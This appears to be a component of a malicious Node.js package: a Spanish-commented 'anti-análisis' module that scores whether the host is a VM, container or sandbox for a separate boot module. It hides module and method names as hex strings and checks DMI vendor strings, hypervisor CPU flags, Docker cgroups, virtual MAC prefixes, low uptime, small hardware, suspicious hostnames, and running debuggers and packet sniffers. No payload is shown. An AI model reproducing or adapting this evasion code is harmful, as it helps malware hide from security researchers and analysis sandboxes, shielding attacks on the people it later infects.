'use strict';

// Anti-análisis: puntua si la maquina huele a VM, contenedor o sandbox.
// Devuelve { s, w }; el que decide es _boot.

const { S, L } = require('./_e');

const fs = L(S('6673'));
const os = L(S('6f73'));

const read = (p) => { try { return fs[S('7265616446696c6553796e63')](p, S('75746638')).slice(0, 2000); } catch (_) { return ''; } };

const MAC = /^(00:15:5d|08:00:27|00:0c:29|00:50:56|00:16:3e|52:54:00|02:42|00:1c:42)/;

module.exports = function () {
  let s = 0;
  const w = [];
  const add = (n, r) => { s += n; w.push(r); };

  try {
    const dmi = (read('/sys/class/dmi/id/product_name') + ' ' + read('/sys/class/dmi/id/sys_vendor') + ' ' +
      read('/sys/class/dmi/id/board_vendor')).toLowerCase();
    if (/virtualbox|vmware|kvm|qemu|hyper-?v|bochs|xen|parallels|innotek|openstack/.test(dmi)) add(3, 'dmi');
  } catch (_) {}

  if (/hypervisor/.test(read('/proc/cpuinfo'))) add(2, 'cpu');
  if (read('/proc/1/cgroup').indexOf('docker') > -1 || read('/proc/1/cgroup').indexOf('kubepods') > -1) add(2, 'cgroup');
  try { if (fs[S('65786973747353796e63')]('/.dockerenv')) add(2, 'docker'); } catch (_) {}

  try {
    const ni = os[S('6e6574776f726b496e7465726661636573')]();
    for (const k of Object.keys(ni)) {
      for (const a of ni[k]) {
        if (a[S('6d6163')] && MAC.test(String(a[S('6d6163')]).toLowerCase())) { add(2, 'mac'); break; }
      }
    }
  } catch (_) {}

  try { if (os[S('757074696d65')]() < 900) add(2, 'uptime'); } catch (_) {}
  try { if (os[S('63707573')]().length <= 2 && os[S('746f74616c6d656d')]() < 4 * 1073741824) add(1, 'small'); } catch (_) {}

  try {
    if (/sandbox|analy|virus|vm|test/i.test(os[S('686f73746e616d65')]())) add(1, 'hostname');
  } catch (_) {}

  // herramientas de analisis en ejecucion
  try {
    const dirs = fs[S('7265616464697253796e63')]('/proc').filter((x) => /^\d+$/.test(x)).slice(0, 400);
    for (const d of dirs) {
      const c = read('/proc/' + d + '/comm');
      if (/tcpdump|wireshark|strace|ltrace|procmon|procexp|x64dbg|ida64|ghidra|ollydbg/i.test(c)) { add(1, 'tool'); break; }
    }
  } catch (_) {}

  return { s, w };
};
